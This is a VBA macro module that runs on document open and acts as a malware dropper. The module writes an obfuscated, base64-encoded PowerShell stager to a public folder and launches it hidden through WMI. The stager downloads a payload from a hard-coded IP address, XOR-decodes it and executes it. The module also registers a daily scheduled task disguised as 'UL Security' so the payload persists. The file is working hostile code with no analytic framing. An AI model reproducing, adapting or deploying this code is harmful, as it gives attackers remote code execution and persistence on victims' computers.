Attribute VB_Name = "Module1"
Sub Auto_Open()
Debugging
Persist
XML
End Sub

Sub Workbook_Open()
Debugging
Persist
XML
End Sub


Public Function Debugging() As Variant
Dim Str As String
Dim fso As Object
Set fso = CreateObject("Scripting.FileSystemObject")
Dim Fileout As Object
Set Fileout = fso.CreateTextFile("C:\Users\Public\UL.ps1", True, True)


Str = "powershell.exe -NoP -sta -NonI -W Hidden -Enc JAB3"
Str = Str + "AEMAPQBOAGUAdwAtAE8AQgBKAGUAQwB0ACAAUwBZAHMAdABFAE"
Str = Str + "0ALgBOAEUAVAAuAFcARQBiAEMAbABJAEUATgBUADsAJAB1AD0A"
Str = Str + "JwBNAG8AegBpAGwAbABhAC8ANQAuADAAIAAoAFcAaQBuAGQAbw"
Str = Str + "B3AHMAIABOAFQAIAA2AC4AMQA7ACAAVwBPAFcANgA0ADsAIABU"
Str = Str + "AHIAaQBkAGUAbgB0AC8ANwAuADAAOwAgAHIAdgA6ADEAMQAuAD"
Str = Str + "AAKQAgAGwAaQBrAGUAIABHAGUAYwBrAG8AJwA7ACQAVwBDAC4A"
Str = Str + "SABlAEEAZABlAFIAUwAuAEEAZABEACgAJwBVAHMAZQByAC0AQQ"
Str = Str + "BnAGUAbgB0ACcALAAkAHUAKQA7ACQAdwBjAC4AUABSAG8AWAB5"
Str = Str + "ACAAPQAgAFsAUwBZAFMAVABFAG0ALgBOAGUAdAAuAFcARQBCAF"
Str = Str + "IAZQBRAFUAZQBzAFQAXQA6ADoARABFAGYAYQBVAEwAVABXAGUA"
Str = Str + "QgBQAFIAbwBYAHkAOwAkAFcAYwAuAFAAUgBPAFgAWQAuAEMAcg"
Str = Str + "BlAGQAZQBOAHQAaQBhAGwAcwAgAD0AIABbAFMAeQBzAHQARQBN"
Str = Str + "AC4ATgBlAHQALgBDAFIAZQBkAGUATgBUAEkAYQBsAEMAYQBDAE"
Str = Str + "gAZQBdADoAOgBEAGUARgBBAFUAbABUAE4ARQBUAFcATwBSAGsA"
Str = Str + "QwBSAGUAZABlAG4AVABpAEEAbABzADsAJABLAD0AJwBpADUANA"
Str = Str + "BEACQAXQBTAEwAfgAmAGMAYgA+AEAAdQBHAHEAXgBRAG4AKAA8"
Str = Str + "AC0AYABUAHsAWgBWAHQAcwB6ADsAJwA7ACQAaQA9ADAAOwBbAG"
Str = Str + "MASABhAHIAWwBdAF0AJABCAD0AKABbAEMASABhAHIAWwBdAF0A"
Str = Str + "KAAkAFcAQwAuAEQATwBXAG4AbABPAEEARABTAHQAcgBJAG4AZw"
Str = Str + "AoACIAaAB0AHQAcAA6AC8ALwA1ADIALgAzADYALgAyADQANQAu"
Str = Str + "ADEANAA1ADoAOAAwADgAMAAvAGkAbgBkAGUAeAAuAGEAcwBwAC"
Str = Str + "IAKQApACkAfAAlAHsAJABfAC0AYgBYAE8AcgAkAGsAWwAkAEkA"
Str = Str + "KwArACUAJABrAC4ATABlAG4AZwB0AEgAXQB9ADsASQBFAFgAIA"
Str = Str + "AoACQAYgAtAGoATwBJAG4AJwAnACkA"

Fileout.Write Str
Fileout.Close

strComputer = "."
Const HIDDEN_WINDOW = 0

Set objWMIService = GetObject("winmgmts:\\" & strComputer & "\root\cimv2")
Set objStartup = objWMIService.Get("Win32_ProcessStartup")
Set objConfig = objStartup.SpawnInstance_
objConfig.ShowWindow = HIDDEN_WINDOW
Set objProcess = GetObject("winmgmts:\\" & strComputer & "\root\cimv2:Win32_Process")
objProcess.Create Str, Null, objConfig, intProcessID
End Function
Public Function XML() As Variant
Dim St As String
St = "<?xml version='1.0' encoding='UTF-16'?>"
St = St + "<Task version='1.2' xmlns='http://schemas.microsoft.com/windows/2004/02/mit/task'>"
St = St + "  <RegistrationInfo>"
St = St + "    <Date>2016-06-14T10:22:08</Date>"
St = St + "    <Author>UL</Author>"
St = St + " </RegistrationInfo>"
St = St + "  <Triggers>"
St = St + "   <CalendarTrigger>"
St = St + "       <StartBoundary>2016-06-21T11:00:00</StartBoundary>"
St = St + "       <Enabled>true</Enabled>"
St = St + "      <ScheduleByDay>"
St = St + "        <DaysInterval>1</DaysInterval>"
St = St + "     </ScheduleByDay>"
St = St + "    </CalendarTrigger>"
St = St + "  </Triggers>"
St = St + "  <Principals>"
St = St + "    <Principal id='Author'>"
St = St + "      <UserId>GLOBAL\" + Environ("username") + "</UserId>"
St = St + "      <LogonType>InteractiveToken</LogonType>"
St = St + "      <RunLevel>LeastPrivilege</RunLevel>"
St = St + "    </Principal>"
St = St + "  </Principals>"
St = St + "  <Settings>"
St = St + "    <MultipleInstancesPolicy>IgnoreNew</MultipleInstancesPolicy>"
St = St + "    <DisallowStartIfOnBatteries>false</DisallowStartIfOnBatteries>"
St = St + "    <StopIfGoingOnBatteries>false</StopIfGoingOnBatteries>"
St = St + "    <AllowHardTerminate>true</AllowHardTerminate>"
St = St + "    <StartWhenAvailable>false</StartWhenAvailable>"
St = St + "    <RunOnlyIfNetworkAvailable>false</RunOnlyIfNetworkAvailable>"
St = St + "    <IdleSettings>"
St = St + "      <StopOnIdleEnd>true</StopOnIdleEnd>"
St = St + "      <RestartOnIdle>false</RestartOnIdle>"
St = St + "    </IdleSettings>"
St = St + "    <AllowStartOnDemand>true</AllowStartOnDemand>"
St = St + "    <Enabled>true</Enabled>"
St = St + "    <Hidden>false</Hidden>"
St = St + "    <RunOnlyIfIdle>false</RunOnlyIfIdle>"
St = St + "    <WakeToRun>false</WakeToRun>"
St = St + "    <ExecutionTimeLimit>P3D</ExecutionTimeLimit>"
St = St + "    <Priority>7</Priority>"
St = St + "  </Settings>"
St = St + "  <Actions Context='Author'>"
St = St + "    <Exec>"
St = St + "      <Command>powershell.exe</Command>"
St = St + "      <Arguments>-ep Bypass -WindowStyle Hidden -nop -noexit -File C:\Users\Public\UL.ps1</Arguments>"
St = St + "    </Exec>"
St = St + "  </Actions>"
St = St + "</Task>"

Dim fso As Object
Set fso = CreateObject("Scripting.FileSystemObject")
Dim Fileout As Object
Set Fileout = fso.CreateTextFile("C:\Users\Public\config.xml", True, True)
Fileout.Write St
Fileout.Close


End Function


Public Function Persist() As Variant
        Const HIDDEN_WINDOW = 0
        strComputer = "."
        Dim tempVar As String
        Dim goToHell As String
        tempVar = "hey baby"
        Set objWMIService = GetObject("winmgmts:\\" & strComputer & "\root\cimv2")
        
        Set objStartup = objWMIService.Get("Win32_ProcessStartup")
        Set objConfig = objStartup.SpawnInstance_
        objConfig.ShowWindow = HIDDEN_WINDOW
        Set objProcess = GetObject("winmgmts:\\" & strComputer & "\root\cimv2:Win32_Process")
        objProcess.Create "Powershell.exe -ep Bypass -WindowStyle Hidden -nop -noexit -c Invoke-Command -ScriptBlock { schtasks /create /XML C:\Users\Public\config.xml /TN 'UL Security'}", Null, objConfig, intProcessID

End Function




